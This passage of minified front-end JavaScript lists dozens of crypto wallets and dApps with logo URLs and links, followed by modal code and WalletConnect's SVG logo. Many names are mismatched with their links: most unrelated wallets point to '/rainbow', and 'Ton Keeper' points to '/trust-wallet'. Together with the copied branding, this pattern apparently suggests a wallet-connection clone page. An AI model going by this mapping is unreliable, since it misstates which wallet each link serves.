      src: "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRcNGtpgLiX1v4FLftesnoApCAq7i8o3uLMC_9tmaYdQYkVpRzLEeoF5RAbEAOjeCmtWuE&usqp=CAU",
    },
    {
      type: "wallet",
      href: "/bitkeep",
      appName: "BitgetWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/68e8063a-ff69-4941-3b40-af09e2fcd700?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Wallet Connect",
      src: "https://images.prismic.io/wallet-connect/65785a56531ac2845a260732_WalletConnect-App-Logo-1024X1024.png?auto=format,compress",
    },
    {
      type: "wallet",
      href: "/trust-wallet",
      appName: "Ton Keeper",
      src: "https://academy-public.coinmarketcap.com/srd-optimized-uploads/2d897ff124c24ec8a786db8478e08bd5.webp",
    },
    {
      type: "wallet",
      href: "/uniswap-wallet",
      appName: "UniswapWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/bff9cf1f-df19-42ce-f62a-87f04df13c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/safe",
      appName: "Safe",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/3913df81-63c2-4413-d60b-8ff83cbed500?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Rainbow",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/7a33d7f1-3d12-4b5c-f3ee-5cd83cb1b500?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/zerion",
      appName: "Zerion",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/73f6f52f-7862-49e7-bb85-ba93ab72cc00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/argent",
      appName: "Argent",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/215158d2-614b-49c9-410f-77aa661c3900?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/spot",
      appName: "Spot",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/1bf33a89-b049-4a1c-d1f6-4dd7419ee400?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Atomic Wallet",
      src: "https://s3.coinmarketcap.com/static-gravity/image/165eecba9a3b42d18b8e5aa864df307c.png",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Solflare",
      src: "https://304015554-files.gitbook.io/~/files/v0/b/gitbook-x-prod.appspot.com/o/spaces%2F-Mgv3_8586v0mVL4zZax%2Ficon%2FWvDTo0Kodwa4awPEQrsO%2Fflarelogo.png?alt=media&token=b115a1f0-a543-4a49-828a-e3ede684055e",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Paper Wallet",
      src: "https://pbs.twimg.com/profile_images/598081353444241409/ADp0L3AP_400x400.png",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "DEX Screener",
      src: "https://play-lh.googleusercontent.com/oWpwJ-j4MS3VOmKInRCyPqiRUSPUKTiwZ0HIi2iTwTKCajg1CkpBXO6-W3nZEVlZmg",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Raydium",
      src: "https://assets.coingecko.com/coins/images/13928/large/PSigc4ie_400x400.jpg?1696513668",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "CMC",
      src: "https://storage.googleapis.com/job-listing-logos/04681c1e-8666-4def-af11-ac6b79aba599.png",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Jupiter",
      src: "https://pbs.twimg.com/profile_images/1661738815890022410/F8y4vBky_400x400.jpg",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Tangem",
      src: "https://play-lh.googleusercontent.com/Dxnvk-9iZuaOEaDExGqxlQ7DYKKqh2D3gsohpCcuwxTReMGuqQaw1rUN7CG80wQHjSU7",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Trezor",
      src: "https://avatars.githubusercontent.com/u/4146447?s=280&v=4",
    },
    {
      type: "wallet",
      href: "/rainbow",
      appName: "Zelcore",
      src: "https://play-lh.googleusercontent.com/dkTKkb0-o9lYwQVaUwhZORDQ70i9qShA4ogs45h8_r39OqqzYWWbKcGALK_7Mg2DWkc",
    },
    {
      type: "wallet",
      href: "/okx-wallet",
      appName: "OKXWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/45f2f08e-fc0c-4d62-3e63-404e72170500?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/robinhood-wallet",
      appName: "RobinhoodWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/dfe0e3e3-5746-4e2b-12ad-704608531500?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/frontier",
      appName: "Frontier",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a78c4d48-32c1-4a9d-52f2-ec7ee08ce200?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/blockchaincom-1",
      appName: "Blockchain.com",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/6f913b80-86c0-46f9-61ca-cc90a1805900?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/omni",
      appName: "Omni",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/2cd67b4c-282b-4809-e7c0-a88cd5116f00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/zengo-wallet",
      appName: "ZengoWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/6133c399-ae32-4eba-0c5a-0fb84492bf00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/1inch-wallet-1",
      appName: "1inchWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/52b1da3c-9e72-40ae-5dac-6142addd9c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/binance-defi-wallet",
      appName: "BinanceWeb3Wallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/ebac7b39-688c-41e3-7912-a4fefba74600?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/exodus",
      appName: "Exodus",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4c16cad4-cac9-4643-6726-c696efaf5200?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/ledger-live",
      appName: "LedgerLive",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a7f416de-aa03-4c5e-3280-ab49269aef00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/mew-wallet",
      appName: "MEWwallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/e2024511-2c9b-46d7-3111-52df3d241700?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/alphawallet",
      appName: "AlphaWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/5b1cddfb-056e-4e78-029a-54de5d70c500?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/keyring-pro",
      appName: "KEYRINGPRO",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/dda0f0fb-34e8-4a57-dcea-b008e7d1ff00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/lobstr-wallet",
      appName: "LOBSTRWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/0dafcaab-0852-47f7-85dd-436b86491d00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/mathwallet",
      appName: "MathWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/26a8f588-3231-4411-60ce-5bb6b805a700?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/unstoppable-domains",
      appName: "UnstoppableDomains",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4725dda0-4471-4d0f-7adf-6bbe8b929c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/obvious",
      appName: "Obvious",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/fe1b9394-55af-4828-a70d-5c5b7de6b200?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/fireblocks",
      appName: "Fireblocks",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/7e1514ba-932d-415d-1bdb-bccb6c2cbc00?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/ambire-wallet",
      appName: "AmbireWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/c39b3a16-1a38-4588-f089-cb7aeb584700?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/infinity-wallet",
      appName: "InfinityWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/9f259366-0bcd-4817-0af9-f78773e41900?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/bridge-wallet-1",
      appName: "BridgeWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/20c3072e-c92e-4902-d4b9-cb2b6ab29100?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/internet-money-wallet",
      appName: "InternetMoneyWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/204b2240-5ce4-4996-6ec4-f06a22726900?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/now-wallet",
      appName: "NOWWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/b6ee4efc-f53e-475b-927b-a7ded6211700?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/bitcoincom-wallet",
      appName: "Bitcoin.comWallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/0d7938e1-9b3b-4d8b-177b-98188c4cf400?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
    {
      type: "wallet",
      href: "/%CE%B1u-wallet",
      appName: "\u03B1Uwallet",
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/40489ba1-6eb0-49a1-a9d4-439fefe52000?projectId=2f05ae7f1116030fde2d36508f472bfb",
    },
  ],
  nl = [
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/f216b371-96cf-409a-9d88-296392b85800?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Zerion",
      type: "App",
      href: "/explorer/zerion",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4725dda0-4471-4d0f-7adf-6bbe8b929c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "UnstoppableDomains",
      type: "App",
      href: "/explorer/unstoppable-domains",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/1e8b0139-f516-4eb9-9038-1ea25795db00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "DEXCoinApp",
      type: "App",
      href: "/explorer/dexcoinapp",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/e8b0bd29-5933-4d1b-aabf-9c70e9f71200?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "NFTClue",
      type: "App",
      href: "/explorer/nftclue",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/02238c0c-7fd9-4b89-646a-fbbae0e09b00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "ContributorCredits",
      type: "App",
      href: "/explorer/contributor-credits",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/5256ba7e-78e2-4104-47ea-64fb08968200?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Oraqle",
      type: "App",
      href: "/explorer/oraqle",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/36ab8eb1-24e8-46a7-7765-0c840f0dc200?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "WEB3JE",
      type: "App",
      href: "/explorer/web3je",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/01771272-b6af-46e3-ad69-00e52de54900?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Zoksh",
      type: "App",
      href: "/explorer/zoksh",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/320a77bc-9dd9-44fb-0309-7fc176e1e500?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "ThetaRarity",
      type: "App",
      href: "/explorer/theta-rarity",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/7f880920-c32b-4f7d-8e9f-ab48f0556600?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Altr",
      type: "App",
      href: "/explorer/altr",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/cd2574fb-fcf7-4310-0d6f-ce56f6a64800?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "TraderDAO",
      type: "App",
      href: "/explorer/traderdao",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4dc14f23-9d37-419c-12c2-11bc14960600?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "THORSwap",
      type: "App",
      href: "/explorer/thorswap",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/11ac53de-cfdc-40a9-49b0-b409d5619e00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "DeltaOne",
      type: "App",
      href: "/explorer/delta-one",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/0b442c16-962d-4de8-a575-968899cb3d00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "0xPlasmaFinance",
      type: "App",
      href: "/explorer/0xplasma-finance",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/d292290e-580a-48b1-7ab0-f35fec878b00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Ektawalletweb",
      type: "App",
      href: "/explorer/ekta-wallet-web",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4c9fc1b1-d3b9-4967-4d82-b3ae20594400?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "LensClaiming",
      type: "App",
      href: "/explorer/lens-claiming",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/0f62cfa7-e5d4-4f91-67df-ca70c1d23f00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Socrates-dev",
      type: "App",
      href: "/explorer/socrates",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/c6d4992b-c10c-45aa-a0e4-8f2d060d5c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "HEREStake",
      type: "App",
      href: "/explorer/here-stake",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/d61342cb-8509-4243-1b4b-b325490feb00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "bastion_app",
      type: "App",
      href: "/explorer/bastion_app",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/24dddd0a-081f-47a9-912b-2b1281161e00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "FirnProtocol",
      type: "App",
      href: "/explorer/firn-protocol",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/f5de7f14-5d71-413b-5f4b-3c15fc87f200?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "ChromaSignet",
      type: "App",
      href: "/explorer/chroma-signet",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a739e624-f0a0-48db-bc92-341b52211c00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "DEXStein",
      type: "App",
      href: "/explorer/dexstein",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/7ce959cc-75cc-4c34-fdfd-a23dccb0ec00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Bitriel",
      type: "App",
      href: "/explorer/bitriel",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/255e6ba2-8dfd-43ad-e88e-57cbb98f6800?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Rabby",
      type: "App",
      href: "/explorer/rabby",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/bfc1b1e1-5fcb-4f9e-5809-e87402f35900?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Snap-shack-Cyberbr...",
      type: "App",
      href: "/explorer/snap-shack-cyberbrokers",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/916c8480-a52d-4f4c-82b5-47cac8c84300?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "trace-gift",
      type: "App",
      href: "/explorer/trace-gift",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4ace2f92-556a-4c19-fe17-51e223bd4600?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "MySabayWeb3",
      type: "App",
      href: "/explorer/mysabay-web3",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/822e40a9-0662-4f19-015f-cf3f8867f100?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Elusiv",
      type: "App",
      href: "/explorer/elusiv",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/64ccf07c-1fba-4473-49e8-dc446e5a5000?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Vision:CryptoWallet",
      type: "App",
      href: "/explorer/vision-crypto-wallet",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4083ef71-8389-4682-ded6-0099236d2e00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "helixid",
      type: "App",
      href: "/explorer/helix-id",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/61abe2ca-b06d-4a8b-de3e-8326f523e900?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Obvious",
      type: "App",
      href: "/explorer/obvious",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a45f2dc1-ce86-4d65-5591-4af84f168300?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "CryptoWodlGame",
      type: "App",
      href: "/explorer/crypto-wodl-game",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/b7051db9-1d4f-4fe3-9241-f577d0cad400?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "HashGuessers",
      type: "App",
      href: "/explorer/hashguessers",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/32b894e5-f91e-4fcd-6891-38d31fa6ba00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "gm-App",
      type: "App",
      href: "/explorer/gm-App",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a798fae2-1104-4e65-92ae-605017aa9900?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "KaononaiProject",
      type: "App",
      href: "/explorer/kaononai-project",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/75c0c024-8b6d-4687-d695-906111b57300?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "MarinadeFinance",
      type: "App",
      href: "/explorer/marinade-finance",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/a50fcabe-7e3d-4e51-dc55-a8af8d365a00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Socrates-Test",
      type: "App",
      href: "/explorer/socrates-test",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/8a7296f6-d66b-417e-cb81-9e94d92d1500?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "OpenTheta",
      type: "App",
      href: "/explorer/opentheta",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/237acac5-62c5-47cb-41a2-5911c3b62700?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "ixir",
      type: "App",
      href: "/explorer/ixir",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4d0695c4-c6a4-4d94-390d-8bb7d3f94300?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "AwardPool",
      type: "App",
      href: "/explorer/award-pool",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/636ade5a-5c0c-4474-c5ed-63efc172e000?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "centic",
      type: "App",
      href: "/explorer/centic",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4bf3892c-3183-457f-cdca-795d08a2c000?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Dashboard",
      type: "App",
      href: "/explorer/dashboard",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/65d3228b-3973-4586-d38f-dc27c2a59a00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Yuzumax",
      type: "App",
      href: "/explorer/yuzumax",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/0f885df6-1659-48fc-1ac4-f5a1bc995f00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "TEXAN",
      type: "App",
      href: "/explorer/texan",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/339b9e9d-e2a7-46eb-4ed3-272321257a00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Broearn",
      type: "App",
      href: "/explorer/broearn",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/51fa27fd-8a21-4de0-c084-528e4a37ad00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "MaskNetwork",
      type: "App",
      href: "/explorer/mask-network",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/1c62c0bb-1910-4650-4b5e-3996b0241000?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "PresaleWorld",
      type: "App",
      href: "/explorer/presaleworld",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/f23601e4-3f9e-4ab1-c865-6b0394944d00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Faye",
      type: "App",
      href: "/explorer/faye",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/21bd1f6c-47b7-432d-7e2f-08b7479c2a00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Swappy",
      type: "App",
      href: "/explorer/swappy",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/46979590-cfd3-467e-8c46-94f378761000?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Equaminity",
      type: "App",
      href: "/explorer/equaminity",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/4bdd8c4f-50d8-48ef-6d76-0b5fc97fec00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Galleria",
      type: "App",
      href: "/explorer/galleria",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/6f972c32-92fd-42b6-050c-013106798e00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "HieSwap",
      type: "App",
      href: "/explorer/hieswap",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/b4eb15e9-f4e9-489b-f320-3d5e52319a00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "AffineDefi",
      type: "App",
      href: "/explorer/affine-defi",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/f4c99c1e-9c69-4326-a578-1b604ff2cc00?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "ConnextBridge",
      type: "App",
      href: "/explorer/connext-bridge",
    },
    {
      src: "https://explorer-api.walletconnect.com/v3/logo/lg/78b67117-7234-4fa1-177c-f03c01e37100?projectId=2f05ae7f1116030fde2d36508f472bfb",
      appName: "Mango",
      type: "App",
      href: "/explorer/mango",
    },
  ];
const ch = {
    data() {
      return { showModal: !1 };
    },
  },
  fh = { class: "" },
  hh = p(
    "svg",
    { viewBox: "0 0 24 24", class: "w-6 h-6 fill-current" },
    [
      p("path", {
        "fill-rule": "evenodd",
        d: "M4 5h16a1 1 0 0 1 0 2H4a1 1 0 1 1 0-2zm0 6h16a1 1 0 0 1 0 2H4a1 1 0 0 1 0-2zm0 6h16a1 1 0 0 1 0 2H4a1 1 0 0 1 0-2z",
      }),
    ],
    -1,
  ),
  uh = [hh],
  dh = { key: 0, class: "modal-masks" },
  ph = { class: "modal-wrapper" },
  gh = { class: "modal-container item-center rounded-lg p-5" },
  mh = { class: "modal-header" },
  bh = { class: "flex justify-between item-center" },
  wh = J(
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1459 238" version="1.1" class="h-6"><title>WalletConnect&#39;s logo</title><g id="Page-1" stroke="none" stroke-width="1" fill="none" fill-rule="evenodd"><g id="walletconnect-logo-2"><path d="M526.766839,130.223822 L506.743339,202.279192 L485.915975,202.279192 L458,96.8269617 L480.873561,96.8269617 L497.462373,173.193962 L498.047001,173.193962 L517.778188,96.8269617 L536.413197,96.8269617 L556.144384,173.193962 L556.729011,173.193962 L573.390902,96.8269617 L596.264463,96.8269617 L568.27541,202.279192 L547.448046,202.279192 L527.424545,130.223822 L526.766839,130.223822 Z M626.665106,188.101969 C635.946072,188.101969 643.619311,182.036456 643.619311,173.559354 L643.619311,167.859233 L627.103577,168.882332 C619.138024,169.46696 614.607159,173.047805 614.607159,178.601768 C614.607159,184.448046 619.430338,188.101969 626.665106,188.101969 Z M619.649573,203.521526 C604.741566,203.521526 593.414403,193.875168 593.414403,179.771024 C593.414403,165.520722 604.376173,157.262855 623.888124,156.0936 L643.619311,154.924344 L643.619311,149.735773 C643.619311,142.427926 638.503818,138.189375 630.465187,138.189375 C622.499633,138.189375 617.457219,142.135612 616.434121,147.908811 L596.922169,147.908811 C597.726033,132.70849 610.660922,122.258269 631.415207,122.258269 C651.511786,122.258269 664.592832,132.635411 664.592832,148.420361 L664.592832,202.279192 L643.984703,202.279192 L643.984703,190.294323 L643.546233,190.294323 C639.161524,198.625269 629.442088,203.521526 619.649573,203.521526 Z M678.843133,202.279192 L678.843133,96.8269617 L700.182046,96.8269617 L700.182046,202.279192 L678.843133,202.279192 Z M715.090054,202.279192 L715.090054,96.8269617 L736.428966,96.8269617 L736.428966,202.279192 L715.090054,202.279192 Z M785.976168,138.043218 C776.622124,138.043218 769.898905,145.13183 769.168121,154.924344 L802.418824,154.924344 C801.980353,144.912594 795.476369,138.043218 785.976168,138.043218 Z M802.711138,178.309455 L822.296167,178.309455 C819.957656,193.655933 805.92659,203.959997 786.560796,203.959997 C762.444901,203.959997 747.975365,188.54044 747.975365,163.474525 C747.975365,138.481689 762.591058,122.258269 785.756933,122.258269 C808.557415,122.258269 822.953874,137.677826 822.953874,161.501407 L822.953874,168.00539 L768.948885,168.00539 L768.948885,169.320803 C768.948885,180.501809 776.037497,188.175048 786.926188,188.175048 C794.745585,188.175048 800.738019,184.301889 802.711138,178.309455 Z M839.615765,105.888692 L860.954677,105.888692 L860.954677,123.939074 L875.424214,123.939074 L875.424214,140.016337 L860.954677,140.016337 L860.954677,177.505591 C860.954677,183.498026 863.877816,186.348086 870.162565,186.348086 C872.062605,186.348086 874.035723,186.201929 875.351136,185.982694 L875.351136,201.694565 C873.158782,202.206114 869.504858,202.571506 865.193229,202.571506 C846.777455,202.571506 839.615765,196.432915 839.615765,181.159515 L839.615765,140.016337 L828.580916,140.016337 L828.580916,123.939074 L839.615765,123.939074 L839.615765,105.888692 Z M935.567794,204.106154 C904.874837,204.106154 885.6552,183.571104 885.6552,149.516538 C885.6552,115.53505 905.020994,95 935.567794,95 C960.926023,95 980.218739,111.077263 981.899543,134.681609 L960.414474,134.681609 C958.368277,121.74672 948.429605,113.269617 935.567794,113.269617 C918.905903,113.269617 908.163368,127.227605 908.163368,149.443459 C908.163368,171.951628 918.759746,185.836537 935.640873,185.836537 C948.721919,185.836537 958.149041,178.163298 960.487552,165.666879 L981.972622,165.666879 C979.487954,189.198146 961.437572,204.106154 935.567794,204.106154 Z M1029.69286,203.959997 C1006.01544,203.959997 990.888195,188.759676 990.888195,163.036055 C990.888195,137.677826 1006.23467,122.258269 1029.69286,122.258269 C1053.15105,122.258269 1068.49753,137.604747 1068.49753,163.036055 C1068.49753,188.832754 1053.37029,203.959997 1029.69286,203.959997 Z M1029.69286,187.663499 C1040.14308,187.663499 1046.79322,178.821004 1046.79322,163.109133 C1046.79322,147.543419 1040.07,138.554767 1029.69286,138.554767 C1019.31572,138.554767 1012.51942,147.543419 1012.51942,163.109133 C1012.51942,178.821004 1019.16956,187.663499 1029.69286,187.663499 Z M1079.4593,202.279192 L1079.4593,123.939074 L1100.06743,123.939074 L1100.06743,137.897061 L1100.5059,137.897061 C1104.67137,128.177625 1112.92924,122.477504 1124.98719,122.477504 C1142.37986,122.477504 1152.17238,133.439275 1152.17238,151.78197 L1152.17238,202.279192 L1130.83346,202.279192 L1130.83346,156.239757 C1130.83346,146.008771 1126.01028,140.162494 1116.437,140.162494 C1106.86373,140.162494 1100.79821,147.178027 1100.79821,157.335934 L1100.79821,202.279192 L1079.4593,202.279192 Z M1165.69189,202.279192 L1165.69189,123.939074 L1186.30002,123.939074 L1186.30002,137.897061 L1186.73849,137.897061 C1190.90396,128.177625 1199.16183,122.477504 1211.21978,122.477504 C1228.61245,122.477504 1238.40497,133.439275 1238.40497,151.78197 L1238.40497,202.279192 